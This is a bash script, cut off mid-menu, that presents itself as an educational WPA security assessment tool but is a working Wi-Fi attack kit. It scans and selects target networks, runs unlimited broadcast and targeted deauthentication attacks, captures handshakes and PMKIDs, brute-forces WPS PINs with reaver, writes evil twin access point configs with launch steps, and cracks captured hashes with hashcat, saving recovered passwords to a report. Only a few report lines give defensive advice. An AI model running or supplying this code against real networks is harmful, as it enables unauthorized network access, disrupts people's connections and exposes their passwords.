#!/bin/bash

################################################################################
# Advanced WPA/WPA2/WPA3 Security Assessment Tool
# CTF & Educational Use Only - Authorized Environments Only
# 
# Features:
# 1. WPA2 Handshake Capture & Cracking
# 2. PMKID Attack (No client needed)
# 3. WPS PIN Brute Force
# 4. Evil Twin/AP Attack Simulation
# 5. Deauthentication Detection & Prevention Testing
# 6. WPA3 Transition Mode Analysis
# 7. Cipher Suite Enumeration
# 8. Report Generation
#
# Requirements: aircrack-ng, hashcat, hcxdumptool, reaver, bettercap
# Tested on: Kali Linux 2024.1, Ubuntu 22.04+
################################################################################

set -euo pipefail

# Colors for output
readonly RED='\033[0;31m'
readonly GREEN='\033[0;32m'
readonly YELLOW='\033[1;33m'
readonly BLUE='\033[0;34m'
readonly MAGENTA='\033[0;35m'
readonly CYAN='\033[0;36m'
readonly NC='\033[0m'
readonly BOLD='\033[1m'

# Configuration
readonly VERSION="2.1.0"
readonly AUTHOR="Security Research Team"
readonly DEFAULT_WORDLIST="/usr/share/wordlists/rockyou.txt"
readonly DEFAULT_RULES="/usr/share/hashcat/rules/best64.rule"
readonly CONFIG_FILE="$HOME/.wpa_assess.conf"

# Global variables
WORK_DIR=""
WIFI_INTERFACE=""
MON_INTERFACE=""
TARGET_BSSID=""
TARGET_ESSID=""
TARGET_CHANNEL=""
TARGET_CLIENT=""
HANDSHAKE_FILE=""
PMKID_FILE=""
REPORT_FILE=""
CAPTURE_PID=""
DEAUTH_PID=""

# Wordlist options
declare -a WORDLISTS=(
    "/usr/share/wordlists/rockyou.txt"
    "/usr/share/wordlists/fasttrack.txt"
    "/usr/share/wordlists/dirb/common.txt"
    "/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt"
    "$HOME/wordlists/custom.txt"
)

# Cipher suites
declare -A CIPHER_SUITES=(
    ["CCMP"]="AES (Recommended)"
    ["TKIP"]="RC4 (Weak)"
    ["CCMP TKIP"]="Mixed (Weak)"
    ["GCMP"]="WPA3"
)

# Attack types
declare -A ATTACK_TYPES=(
    [1]="Handshake Capture"
    [2]="PMKID Attack"
    [3]="WPS PIN Attack"
    [4]="Evil Twin Simulation"
    [5]="Cipher Suite Test"
    [6]="Deauth Detection"
    [7]="Full Security Audit"
)

################################################################################
# Core Functions
################################################################################

print_banner() {
    clear
    echo -e "${CYAN}"
    echo "╔═══════════════════════════════════════════════════════════════╗"
    echo "║    ${BOLD}Advanced WPA/WPA2/WPA3 Security Assessment Tool${NC}${CYAN}         ║"
    echo "║                     ${BOLD}Version $VERSION${NC}${CYAN}                           ║"
    echo "║          ${BOLD}FOR AUTHORIZED EDUCATIONAL USE ONLY${NC}${CYAN}                ║"
    echo "╚═══════════════════════════════════════════════════════════════╝"
    echo -e "${NC}"
    echo -e "${YELLOW}[!]${NC} Legal Disclaimer: Use only on networks you own or have explicit permission to test."
    echo ""
}

print_section() {
    echo -e "\n${BLUE}╔═══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${BLUE}║${BOLD} $1${NC}${BLUE} ║${NC}"
    echo -e "${BLUE}╚═══════════════════════════════════════════════════════════════╝${NC}"
}

print_info() { echo -e "${BLUE}[*]${NC} $1"; }
print_success() { echo -e "${GREEN}[+]${NC} $1"; }
print_warning() { echo -e "${YELLOW}[!]${NC} $1"; }
print_error() { echo -e "${RED}[-]${NC} $1"; }
print_debug() { echo -e "${MAGENTA}[DEBUG]${NC} $1"; }

check_root() {
    if [[ $EUID -ne 0 ]]; then
        print_error "This script requires root privileges (use sudo)"
        exit 1
    fi
}

check_dependencies() {
    print_section "Dependency Check"
    
    local deps=("aircrack-ng" "airodump-ng" "aireplay-ng" "hashcat" "iw" "ip")
    local optional_deps=("reaver" "bully" "hcxdumptool" "hcxpcaptool" "bettercap" "hostapd" "dnsmasq")
    
    local missing=()
    local missing_optional=()
    
    for dep in "${deps[@]}"; do
        if ! command -v "$dep" &> /dev/null; then
            missing+=("$dep")
        fi
    done
    
    for dep in "${optional_deps[@]}"; do
        if ! command -v "$dep" &> /dev/null; then
            missing_optional+=("$dep")
        fi
    done
    
    if [[ ${#missing[@]} -gt 0 ]]; then
        print_error "Missing required dependencies: ${missing[*]}"
        echo ""
        print_info "Install with:"
        echo "  sudo apt update && sudo apt install aircrack-ng hashcat-utils"
        echo ""
        print_info "For hashcat-utils (cap2hccapx):"
        echo "  git clone https://github.com/hashcat/hashcat-utils.git"
        echo "  cd hashcat-utils/src && make"
        echo "  sudo cp cap2hccapx.bin /usr/local/bin/cap2hccapx"
        exit 1
    fi
    
    print_success "All required dependencies found"
    
    if [[ ${#missing_optional[@]} -gt 0 ]]; then
        print_warning "Missing optional dependencies: ${missing_optional[*]}"
        echo "These enable additional attack vectors but are not required."
    fi
    
    # Check for GPU support
    if hashcat -I 2>/dev/null | grep -q "CUDA"; then
        print_success "CUDA GPU detected - hashcat will use GPU acceleration"
    elif hashcat -I 2>/dev/null | grep -q "OpenCL"; then
        print_success "OpenCL GPU detected - hashcat will use GPU acceleration"
    else
        print_warning "No GPU detected - hashcat will run in CPU mode (slow)"
    fi
}

initialize_environment() {
    WORK_DIR="$HOME/wpa_audit_$(date +%Y%m%d_%H%M%S)"
    REPORT_FILE="$WORK_DIR/report_$(date +%s).md"
    
    mkdir -p "$WORK_DIR/logs"
    mkdir -p "$WORK_DIR/captures"
    mkdir -p "$WORK_DIR/wordlists"
    
    print_success "Workspace created: $WORK_DIR"
    
    # Save configuration
    cat > "$WORK_DIR/config.env" << EOF
WORK_DIR=$WORK_DIR
DATE=$(date)
INTERFACE=$WIFI_INTERFACE
MONITOR_INTERFACE=$MON_INTERFACE
EOF
}

select_interface() {
    print_section "Interface Selection"
    
    local interfaces=($(iw dev | grep -E "Interface|type managed" | awk '/Interface/{print $2}'))
    
    if [[ ${#interfaces[@]} -eq 0 ]]; then
        print_error "No wireless interfaces found"
        exit 1
    fi
    
    echo "Available interfaces:"
    for i in "${!interfaces[@]}"; do
        local driver=$(ethtool -i "${interfaces[$i]}" 2>/dev/null | grep driver | awk '{print $2}' || echo "Unknown")
        echo "  $((i+1))) ${interfaces[$i]} ($driver)"
    done
    
    echo ""
    read -rp "Select interface [1-${#interfaces[@]}]: " choice
    
    if [[ ! "$choice" =~ ^[0-9]+$ ]] || (( choice < 1 || choice > ${#interfaces[@]} )); then
        print_error "Invalid selection"
        exit 1
    fi
    
    WIFI_INTERFACE="${interfaces[$((choice-1))]}"
    print_success "Selected interface: $WIFI_INTERFACE"
    
    # Check interface capabilities
    local phy=$(cat "/sys/class/net/$WIFI_INTERFACE/phy80211/name" 2>/dev/null || echo "unknown")
    local monitor_support=$(iw phy "$phy" info 2>/dev/null | grep -c "monitor mode")
    
    if [[ $monitor_support -eq 0 ]]; then
        print_warning "Interface may not support monitor mode"
    fi
}

enable_monitor_mode() {
    print_info "Configuring interface for monitor mode..."
    
    # Kill interfering processes
    airmon-ng check kill > "$WORK_DIR/logs/airmon_kill.log" 2>&1
    
    # Start monitor mode
    if airmon-ng start "$WIFI_INTERFACE" > "$WORK_DIR/logs/monitor_start.log" 2>&1; then
        # Try to find monitor interface
        local possible_interfaces=("${WIFI_INTERFACE}mon" "wlan0mon" "mon0" "wlp4s0mon")
        
        for iface in "${possible_interfaces[@]}"; do
            if iwconfig "$iface" 2>/dev/null | grep -q "Mode:Monitor"; then
                MON_INTERFACE="$iface"
                break
            fi
        done
        
        if [[ -n "$MON_INTERFACE" ]]; then
            print_success "Monitor mode enabled on: $MON_INTERFACE"
            
            # Set channel to auto
            iwconfig "$MON_INTERFACE" channel auto
        else
            print_error "Could not determine monitor interface"
            exit 1
        fi
    else
        print_error "Failed to enable monitor mode"
        exit 1
    fi
}

scan_networks() {
    print_section "Network Discovery"
    
    local scan_time=${1:-60}
    local scan_file="$WORK_DIR/captures/network_scan"
    
    print_info "Scanning for 60 seconds (press Ctrl+C to stop early)..."
    
    # Run airodump in background
    timeout "$scan_time" airodump-ng "$MON_INTERFACE" \
        --write "$scan_file" \
        --output-format csv \
        --band abg \
        --write-interval 2 \
        2>/dev/null &
    
    local airodump_pid=$!
    
    # Show progress
    for i in $(seq 1 "$scan_time"); do
        echo -ne "\rScanning... $i/$scan_time seconds"
        sleep 1
        if ! kill -0 "$airodump_pid" 2>/dev/null; then
            break
        fi
    done
    echo ""
    
    # Kill if still running
    kill -9 "$airodump_pid" 2>/dev/null || true
    
    # Parse and display results
    if [[ -f "${scan_file}-01.csv" ]]; then
        print_success "Scan completed. Networks found:"
        echo ""
        
        # Parse CSV and format output
        awk -F',' 'NR > 1 && NR < 20 && $1 != "" {
            printf "%-20s %-18s %-4s %-8s %-12s %s\n", 
                substr($14,1,20), $1, $4, $6, $8, $7
        }' "${scan_file}-01.csv" | head -20
        
        echo ""
        print_info "Full scan data: ${scan_file}-01.csv"
        
        # Extract unique SSIDs for targeting
        local ssids=$(awk -F',' 'NR > 1 && $14 != "" {print $14}' "${scan_file}-01.csv" | sort -u)
        echo -e "\n${YELLOW}Available SSIDs:${NC}"
        echo "$ssids" | nl -w 3 | head -20
    else
        print_error "No networks found or scan failed"
        return 1
    fi
}

select_target() {
    print_section "Target Selection"
    
    if [[ ! -f "$WORK_DIR/captures/network_scan-01.csv" ]]; then
        print_error "No scan data found. Please run scan first."
        return 1
    fi
    
    # Parse and display targets with more details
    awk -F',' 'NR > 1 && $1 != "" {
        printf "[%2d] %-20s BSSID:%-18s CH:%-3s PWR:%-4s ENC:%-12s CIPHER:%-10s\n", 
            NR-1, substr($14,1,20), $1, $4, $6, $8, $7
    }' "$WORK_DIR/captures/network_scan-01.csv" | head -30
    
    echo ""
    read -rp "Select target number (or enter BSSID manually): " choice
    
    if [[ "$choice" =~ ^[0-9]+$ ]]; then
        # Get by line number
        TARGET_BSSID=$(awk -F',' -v line=$((choice+1)) 'NR == line {print $1}' "$WORK_DIR/captures/network_scan-01.csv")
        TARGET_ESSID=$(awk -F',' -v line=$((choice+1)) 'NR == line {print $14}' "$WORK_DIR/captures/network_scan-01.csv" | tr -d '\n')
        TARGET_CHANNEL=$(awk -F',' -v line=$((choice+1)) 'NR == line {print $4}' "$WORK_DIR/captures/network_scan-01.csv")
    else
        # Use as BSSID
        TARGET_BSSID="$choice"
        
        # Try to find ESSID and channel from scan
        TARGET_ESSID=$(awk -F',' -v bssid="$TARGET_BSSID" '$1 == bssid {print $14}' "$WORK_DIR/captures/network_scan-01.csv" | head -1)
        TARGET_CHANNEL=$(awk -F',' -v bssid="$TARGET_BSSID" '$1 == bssid {print $4}' "$WORK_DIR/captures/network_scan-01.csv" | head -1)
        
        if [[ -z "$TARGET_ESSID" ]]; then
            print_warning "ESSID not found in scan, please enter manually:"
            read -rp "ESSID: " TARGET_ESSID
        fi
        
        if [[ -z "$TARGET_CHANNEL" ]]; then
            print_warning "Channel not found, please enter manually:"
            read -rp "Channel: " TARGET_CHANNEL
        fi
    fi
    
    # Validate BSSID format
    if [[ ! "$TARGET_BSSID" =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]]; then
        print_error "Invalid BSSID format: $TARGET_BSSID"
        return 1
    fi
    
    print_success "Target selected:"
    echo "  BSSID:   $TARGET_BSSID"
    echo "  ESSID:   $TARGET_ESSID"
    echo "  Channel: $TARGET_CHANNEL"
    
    # Ask for client targeting
    echo ""
    read -rp "Target specific client MAC (optional, for deauth attacks): " TARGET_CLIENT
}

capture_handshake() {
    print_section "WPA Handshake Capture"
    
    local capture_file="$WORK_DIR/captures/handshake_$(date +%s)"
    
    print_info "Starting capture on channel $TARGET_CHANNEL..."
    print_info "Capture file: $capture_file"
    
    # Start airodump for target
    airodump-ng "$MON_INTERFACE" \
        --channel "$TARGET_CHANNEL" \
        --bssid "$TARGET_BSSID" \
        --write "$capture_file" \
        --output-format pcap \
        --write-interval 1 \
        > "$WORK_DIR/logs/airodump.log" 2>&1 &
    
    CAPTURE_PID=$!
    
    # Give time to start
    sleep 3
    
    print_info "Airodump-ng started (PID: $CAPTURE_PID)"
    echo ""
    print_info "Options:"
    echo "  1) Wait for natural handshake (passive)"
    echo "  2) Deauth attack to force reconnection"
    echo "  3) Deauth specific client only"
    echo "  4) Cancel and return"
    
    read -rp "Select option [1-4]: " capture_option
    
    case $capture_option in
        2)
            print_warning "Starting broadcast deauth attack (all clients)..."
            aireplay-ng --deauth 0 -a "$TARGET_BSSID" "$MON_INTERFACE" \
                > "$WORK_DIR/logs/deauth.log" 2>&1 &
            DEAUTH_PID=$!
            print_info "Deauth attack running (PID: $DEAUTH_PID)"
            ;;
        3)
            if [[ -n "$TARGET_CLIENT" ]]; then
                print_warning "Starting targeted deauth attack..."
                aireplay-ng --deauth 10 -a "$TARGET_BSSID" -c "$TARGET_CLIENT" "$MON_INTERFACE" \
                    > "$WORK_DIR/logs/deauth.log" 2>&1 &
                DEAUTH_PID=$!
            else
                print_error "No client MAC specified"
            fi
            ;;
    esac
    
    echo ""
    print_info "Waiting for handshake... (Press Enter when captured)"
    print_warning "Look for 'WPA handshake: XX:XX:XX:XX:XX:XX' in the terminal"
    read -r
    
    # Stop capture
    kill "$CAPTURE_PID" 2>/dev/null || true
    
    if [[ -n "$DEAUTH_PID" ]]; then
        kill "$DEAUTH_PID" 2>/dev/null || true
    fi
    
    sleep 2
    
    # Find the capture file
    local cap_file=$(ls -t "${capture_file}"*.cap 2>/dev/null | head -1)
    
    if [[ -z "$cap_file" ]]; then
        print_error "No capture file found"
        return 1
    fi
    
    # Verify handshake
    print_info "Verifying handshake..."
    if aircrack-ng "$cap_file" 2>/dev/null | grep -q "1 handshake"; then
        HANDSHAKE_FILE="$cap_file"
        print_success "Handshake captured successfully!"
        print_info "File: $HANDSHAKE_FILE"
        return 0
    else
        print_error "No valid handshake found"
        print_info "Try increasing deauth count or waiting longer"
        return 1
    fi
}

pmkid_attack() {
    print_section "PMKID Attack (No Client Required)"
    
    if ! command -v hcxdumptool &> /dev/null; then
        print_error "hcxdumptool not installed"
        print_info "Install: sudo apt install hcxdumptool"
        return 1
    fi
    
    local pmkid_file="$WORK_DIR/captures/pmkid_$(date +%s).pcapng"
    
    print_info "Starting PMKID capture for 120 seconds..."
    print_warning "This attack works against routers that broadcast PMKID in EAPOL frames"
    
    # Capture PMKID
    timeout 120 hcxdumptool -i "$MON_INTERFACE" \
        --filterlist_ap="$TARGET_BSSID" \
        --filtermode=2 \
        -o "$pmkid_file" \
        > "$WORK_DIR/logs/pmkid_capture.log" 2>&1
    
    if [[ ! -s "$pmkid_file" ]]; then
        print_error "No PMKID captured - target may not be vulnerable"
        return 1
    fi
    
    # Convert to hashcat format
    local hash_file="$WORK_DIR/captures/pmkid_hash"
    hcxpcaptool -z "$hash_file" "$pmkid_file" > "$WORK_DIR/logs/pmkid_convert.log" 2>&1
    
    if [[ ! -s "$hash_file" ]]; then
        print_error "Failed to extract PMKID hash"
        return 1
    fi
    
    PMKID_FILE="$hash_file"
    print_success "PMKID captured!"
    print_info "Hash file: $PMKID_FILE"
    
    # Show hash
    echo ""
    print_info "PMKID Hash:"
    cat "$PMKID_FILE"
    echo ""
    
    return 0
}

wps_attack() {
    print_section "WPS PIN Attack"
    
    if ! command -v reaver &> /dev/null && ! command -v bully &> /dev/null; then
        print_error "Neither reaver nor bully is installed"
        print_info "Install: sudo apt install reaver bully"
        return 1
    fi
    
    print_warning "WPS attack can take 4-10 hours. Continue? [y/N]"
    read -r response
    
    if [[ ! "$response" =~ ^[Yy]$ ]]; then
        return 1
    fi
    
    local wps_log="$WORK_DIR/logs/wps_attack.log"
    
    print_info "Checking WPS lock status..."
    wash -i "$MON_INTERFACE" -c "$TARGET_CHANNEL" 2>/dev/null | grep "$TARGET_BSSID"
    
    echo ""
    print_info "Starting WPS PIN attack..."
    
    # Try reaver first
    if command -v reaver &> /dev/null; then
        print_info "Using reaver..."
        reaver -i "$MON_INTERFACE" \
            -b "$TARGET_BSSID" \
            -c "$TARGET_CHANNEL" \
            -vv \
            -K 1 \
            -N \
            -d 2 \
            -T 2 \
            > "$wps_log" 2>&1 &
        
        local reaver_pid=$!
        print_info "Reaver started (PID: $reaver_pid)"
        echo "Check progress in: $wps_log"
    fi
    
    return 0
}

evil_twin_simulation() {
    print_section "Evil Twin Attack Simulation"
    
    print_warning "This will create a rogue access point. Continue? [y/N]"
    read -r response
    
    if [[ ! "$response" =~ ^[Yy]$ ]]; then
        return 1
    fi
    
    if ! command -v hostapd &> /dev/null || ! command -v dnsmasq &> /dev/null; then
        print_error "Required tools not installed"
        print_info "Install: sudo apt install hostapd dnsmasq"
        return 1
    fi
    
    # Create hostapd config
    local hostapd_conf="$WORK_DIR/evil_twin/hostapd.conf"
    local dnsmasq_conf="$WORK_DIR/evil_twin/dnsmasq.conf"
    
    mkdir -p "$WORK_DIR/evil_twin"
    
    cat > "$hostapd_conf" << EOF
interface=wlan1
driver=nl80211
ssid=$TARGET_ESSID
channel=$TARGET_CHANNEL
hw_mode=g
auth_algs=1
wpa=2
wpa_passphrase=Password123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP CCMP
rsn_pairwise=CCMP
EOF
    
    cat > "$dnsmasq_conf" << EOF
interface=wlan1
dhcp-range=10.0.0.10,10.0.0.100,255.255.255.0,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,8.8.8.8
server=8.8.8.8
log-queries
log-dhcp
EOF
    
    print_info "Config created. To start Evil Twin:"
    echo "1. Create second interface: airmon-ng start $WIFI_INTERFACE"
    echo "2. Start hostapd: hostapd $hostapd_conf"
    echo "3. Start dnsmasq: dnsmasq -C $dnsmasq_conf"
    echo "4. Set IP: ifconfig wlan1 10.0.0.1 netmask 255.255.255.0"
    echo ""
    print_warning "This is for simulation only - do not use for unauthorized access"
}

select_wordlist() {
    print_section "Wordlist Selection"
    
    echo "Available wordlists:"
    for i in "${!WORDLISTS[@]}"; do
        if [[ -f "${WORDLISTS[$i]}" ]]; then
            local size=$(du -h "${WORDLISTS[$i]}" 2>/dev/null | cut -f1)
            local lines=$(wc -l "${WORDLISTS[$i]}" 2>/dev/null | awk '{print $1}')
            printf "  %2d) %-40s (%s, %'d lines)\n" $((i+1)) "$(basename "${WORDLISTS[$i]}")" "$size" "$lines"
        fi
    done
    
    echo ""
    echo "  99) Use custom wordlist"
    echo "   0) Generate custom wordlist"
    echo ""
    
    read -rp "Select wordlist [1-${#WORDLISTS[@]}, 99, 0]: " choice
    
    case $choice in
        99)
            read -rp "Enter path to custom wordlist: " custom_wordlist
            if [[ -f "$custom_wordlist" ]]; then
                echo "$custom_wordlist"
            else
                print_error "File not found: $custom_wordlist"
                select_wordlist
            fi
            ;;
        0)
            generate_wordlist
            ;;
        *)
            if [[ "$choice" =~ ^[0-9]+$ ]] && (( choice >= 1 && choice <= ${#WORDLISTS[@]} )); then
                echo "${WORDLISTS[$((choice-1))]}"
            else
                print_error "Invalid selection"
                select_wordlist
            fi
            ;;
    esac
}

generate_wordlist() {
    print_section "Custom Wordlist Generation"
    
    local wordlist_file="$WORK_DIR/wordlists/custom_$(date +%s).txt"
    
    echo "Wordlist generation options:"
    echo "  1) Common passwords + variations"
    echo "  2) Date-based passwords (YYYY, YYYYMMDD, etc.)"
    echo "  3) Phone numbers"
    echo "  4) Custom pattern"
    
    read -rp "Select option [1-4]: " gen_option
    
    case $gen_option in
        1)
            print_info "Generating common passwords with variations..."
            # Base words
            cat > "$wordlist_file" << EOF
password
Password
P@ssw0rd
P@ssword123
admin
Admin
123456
12345678
123456789
qwerty
letmein
welcome
monkey
football
baseball
EOF
            
            # Add variations
            for i in {1..999}; do
                echo "password$i"
                echo "Password$i"
                echo "Password@$i"
                echo "P@ssw0rd$i"
            done >> "$wordlist_file"
            ;;
        2)
            print_info "Generating date-based passwords..."
            for year in {2000..2024}; do
                echo "$year"
                echo "password$year"
                for month in 01 02 03 04 05 06 07 08 09 10 11 12; do
                    for day in 01 15 31; do
                        echo "${year}${month}${day}"
                        echo "Password@${year}${month}${day}"
                    done
                done
            done > "$wordlist_file"
            ;;
        3)
            print_info "Generating phone number variations..."
            read -rp "Enter area code (optional): " area_code
            for i in {1000000..9999999}; do
                if [[ -n "$area_code" ]]; then
                    echo "${area_code}${i}"
                    echo "${area_code}-${i}"
                    echo "${area_code}.${i}"
                fi
                echo "$i"
            done | head -100000 > "$wordlist_file"
            ;;
        4)
            read -rp "Enter base word: " base_word
            read -rp "Enter suffix numbers (e.g., '1-999'): " suffix_range
            
            if [[ "$suffix_range" =~ ^([0-9]+)-([0-9]+)$ ]]; then
                start=${BASH_REMATCH[1]}
                end=${BASH_REMATCH[2]}
                
                for ((i=start; i<=end; i++)); do
                    echo "${base_word}${i}"
                    echo "${base_word}@${i}"
                    echo "${base_word}#${i}"
                    echo "${base_word}_${i}"
                done > "$wordlist_file"
            fi
            ;;
    esac
    
    if [[ -f "$wordlist_file" ]]; then
        local lines=$(wc -l "$wordlist_file" | awk '{print $1}')
        print_success "Generated wordlist with $lines entries: $wordlist_file"
        echo "$wordlist_file"
    else
        print_error "Failed to generate wordlist"
        select_wordlist
    fi
}

crack_handshake() {
    print_section "Password Cracking"
    
    if [[ -z "$HANDSHAKE_FILE" ]] && [[ -z "$PMKID_FILE" ]]; then
        print_error "No handshake or PMKID captured"
        return 1
    fi
    
    local hash_file=""
    local hash_type=""
    
    if [[ -n "$HANDSHAKE_FILE" ]]; then
        # Convert handshake to hashcat format
        print_info "Converting handshake to hashcat format..."
        local hccapx_file="$WORK_DIR/captures/handshake.hccapx"
        
        if command -v cap2hccapx &> /dev/null; then
            cap2hccapx "$HANDSHAKE_FILE" "$hccapx_file" > "$WORK_DIR/logs/convert.log" 2>&1
        elif command -v cap2hccapx.bin &> /dev/null; then
            cap2hccapx.bin "$HANDSHAKE_FILE" "$hccapx_file" > "$WORK_DIR/logs/convert.log" 2>&1
        else
            print_error "cap2hccapx not found"
            print_info "Convert manually: https://hashcat.net/cap2hashcat/"
            return 1
        fi
        
        if [[ -s "$hccapx_file" ]]; then
            hash_file="$hccapx_file"
            hash_type="2500"  # WPA/WPA2
            print_success "Handshake converted successfully"
        else
            print_error "Failed to convert handshake"
            return 1
        fi
    else
        hash_file="$PMKID_FILE"
        hash_type="16800"  # PMKID
    fi
    
    local wordlist=$(select_wordlist)
    
    echo ""
    print_info "Attack Options:"
    echo "  1) Straight dictionary attack"
    echo "  2) Dictionary with rules"
    echo "  3) Brute-force (digits)"
    echo "  4) Brute-force (lowercase)"
    echo "  5) Hybrid attack"
    echo "  6) Custom mask attack"
    
    read -rp "Select attack type [1-6]: " attack_type
    
    local hashcat_cmd="hashcat -m $hash_type -w 3 --status --status-timer=10"
    
    case $attack_type in
        1)
            print_info "Starting dictionary attack..."
            $hashcat_cmd -a 0 "$hash_file" "$wordlist"
            ;;
        2)
            if [[ -f "$DEFAULT_RULES" ]]; then
                print_info "Starting dictionary attack with rules..."
                $hashcat_cmd -a 0 "$hash_file" "$wordlist" -r "$DEFAULT_RULES"
            else
                print_warning "Default rules not found, using best64"
                $hashcat_cmd -a 0 "$hash_file" "$wordlist" -r /usr/share/hashcat/rules/best64.rule
            fi
            ;;
        3)
            print_info "Starting brute-force (8 digits)..."
            echo "This may take ~60 minutes on GPU, ~10 hours on CPU"
            $hashcat_cmd -a 3 "$hash_file" "?d?d?d?d?d?d?d?d"
            ;;
        4)
            print_warning "Brute-force 8 lowercase letters will take VERY long"
            print_warning "Estimated: 7 years on 8xGPU, 100+ years on CPU"
            read -rp "Continue? [y/N]: " confirm
            if [[ "$confirm" =~ ^[Yy]$ ]]; then
                $hashcat_cmd -a 3 "$hash_file" "?l?l?l?l?l?l?l?l"
            fi
            ;;
        5)
            read -rp "Enter suffix pattern (e.g., ?d?d?d for 3 digits): " suffix
            print_info "Starting hybrid attack (wordlist + $suffix)..."
            $hashcat_cmd -a 6 "$hash_file" "$wordlist" "$suffix"
            ;;
        6)
            read -rp "Enter custom mask (?l=lower, ?u=upper, ?d=digit, ?s=special): " custom_mask
            print_info "Starting custom mask attack..."
            $hashcat_cmd -a 3 "$hash_file" "$custom_mask"
            ;;
    esac
    
    # Show results
    echo ""
    print_info "Cracking session finished."
    
    if hashcat -m "$hash_type" "$hash_file" --show 2>/dev/null | grep -q ":"; then
        print_success "Password found!"
        hashcat -m "$hash_type" "$hash_file" --show
        echo "Password saved to: $WORK_DIR/cracked.txt"
        hashcat -m "$hash_type" "$hash_file" --show > "$WORK_DIR/cracked.txt"
    else
        print_error "Password not found"
    fi
}

analyze_security() {
    print_section "Security Analysis"
    
    print_info "Analyzing target network security..."
    
    # Check for WPS
    print_info "Checking WPS status..."
    wash -i "$MON_INTERFACE" -c "$TARGET_CHANNEL" 2>/dev/null | grep -A5 "$TARGET_BSSID" \
        > "$WORK_DIR/analysis/wps_scan.txt" 2>&1 || true
    
    # Check cipher
    print_info "Analyzing cipher suite..."
    airodump-ng "$MON_INTERFACE" --bssid "$TARGET_BSSID" --channel "$TARGET_CHANNEL" \
        --write "$WORK_DIR/analysis/cipher_check" --output-format csv \
        --write-interval 1 --output-format csv >/dev/null 2>&1 &
    local pid=$!
    sleep 3
    kill $pid 2>/dev/null
    
    # Generate report
    generate_report
}

generate_report() {
    print_section "Generating Report"
    
    cat > "$REPORT_FILE" << EOF
# WPA/WPA2 Security Assessment Report
## Generated: $(date)
## Target: $TARGET_ESSID ($TARGET_BSSID)

## Executive Summary
- **Target BSSID**: $TARGET_BSSID
- **ESSID**: $TARGET_ESSID
- **Channel**: $TARGET_CHANNEL
- **Assessment Date**: $(date)
- **Tool Version**: $VERSION

## Capture Results
EOF
    
    if [[ -n "$HANDSHAKE_FILE" ]]; then
        echo "- **Handshake Captured**: Yes" >> "$REPORT_FILE"
        echo "  - File: $HANDSHAKE_FILE" >> "$REPORT_FILE"
        echo "  - Size: $(du -h "$HANDSHAKE_FILE" 2>/dev/null | cut -f1)" >> "$REPORT_FILE"
    else
        echo "- **Handshake Captured**: No" >> "$REPORT_FILE"
    fi
    
    if [[ -n "$PMKID_FILE" ]]; then
        echo "- **PMKID Captured**: Yes" >> "$REPORT_FILE"
        echo "  - File: $PMKID_FILE" >> "$REPORT_FILE"
    else
        echo "- **PMKID Captured**: No" >> "$REPORT_FILE"
    fi
    
    cat >> "$REPORT_FILE" << EOF

## Attack Vectors Tested
EOF
    
    # Add attack results
    if [[ -f "$WORK_DIR/cracked.txt" ]]; then
        echo "- **Password Cracked**: YES" >> "$REPORT_FILE"
        echo "  - Password: $(cat "$WORK_DIR/cracked.txt")" >> "$REPORT_FILE"
    else
        echo "- **Password Cracked**: NO (or not attempted)" >> "$REPORT_FILE"
    fi
    
    cat >> "$REPORT_FILE" << EOF

## Security Recommendations
1. **Upgrade to WPA3** if devices support it
2. **Use long, random passwords** (20+ characters)
3. **Disable WPS** on the router
4. **Enable 802.11w** (Management Frame Protection)
5. **Use unique SSIDs** not in rainbow tables
6. **Segment networks** (IoT, guests, main)
7. **Monitor for deauth attacks** with WIDS

## Files Generated
- Full capture files: $WORK_DIR/captures/
- Logs: $WORK_DIR/logs/
- This report: $REPORT_FILE

## Commands Used
\`\`\`
# Handshake capture
airodump-ng $MON_INTERFACE --bssid $TARGET_BSSID --channel $TARGET_CHANNEL

# Deauth attack
aireplay-ng --deauth 10 -a $TARGET_BSSID $MON_INTERFACE

# Hashcat cracking
hashcat -m 2500 handshake.hccapx wordlist.txt
\`\`\`

---

*Report generated by WPA Security Assessment Tool v$VERSION*
*For authorized educational use only*
EOF
    
    print_success "Report generated: $REPORT_FILE"
    
    # Also create a simple text summary
    cat > "$WORK_DIR/summary.txt" << EOF
=== WPA ASSESSMENT SUMMARY ===
Date: $(date)
Target: $TARGET_ESSID ($TARGET_BSSID)
Channel: $TARGET_CHANNEL

RESULTS:
- Handshake captured: $(if [ -n "$HANDSHAKE_FILE" ]; then echo "YES"; else echo "NO"; fi)
- PMKID captured: $(if [ -n "$PMKID_FILE" ]; then echo "YES"; else echo "NO"; fi)
- Password cracked: $(if [ -f "$WORK_DIR/cracked.txt" ]; then echo "YES - $(cat "$WORK_DIR/cracked.txt")"; else echo "NO"; fi)

WORK DIRECTORY: $WORK_DIR
EOF
    
    print_info "Summary file: $WORK_DIR/summary.txt"
}

cleanup() {
    print_section "Cleanup"
    
    print_info "Stopping all processes..."
    
    # Kill background processes
    for pid in "$CAPTURE_PID" "$DEAUTH_PID"; do
        if [[ -n "$pid" ]] && kill -0 "$pid" 2>/dev/null; then
            kill -9 "$pid" 2>/dev/null || true
        fi
    done
    
    # Stop monitor mode
    if [[ -n "$MON_INTERFACE" ]]; then
        print_info "Disabling monitor mode..."
        airmon-ng stop "$MON_INTERFACE" >/dev/null 2>&1 || true
        ip link set "$WIFI_INTERFACE" down >/dev/null 2>&1 || true
        ip link set "$WIFI_INTERFACE" up >/dev/null 2>&1 || true
    fi
    
    # Restart network manager
    print_info "Restarting network services..."
    systemctl restart NetworkManager 2>/dev/null || \
    service network-manager restart 2>/dev/null || \
    systemctl restart networking 2>/dev/null || true
    
    print_success "Cleanup completed"
}

show_menu() {
    while true; do
        print_section "Main Menu"
        
        echo "Select operation:"
        echo ""
        echo "  1) Scan for networks"
        echo "  2) Select target network"
        echo "  3) Capture WPA handshake"
        echo "  4) PMKID attack (no client)"
        echo "  5) WPS PIN attack"
        echo "  6) Evil Twin simulation"
        echo "  7) Crack captured hash"
        echo "  8) Security analysis"
        echo "  9) Generate report"
        echo ""
        echo "  d) Debug information"
        echo "  c) Cleanup and exit"
        echo "  q) Quick exit"
        echo ""
        
        if [[ -n "$TARGET_BSSID" ]]; then
            echo -e "${GREEN}Current target: $TARGET_ESSID ($TARGET_BSSID)${NC}"
        fi
        
        read -rp "Selection [1-9, d, c, q]: " choice
        
        case $choice in
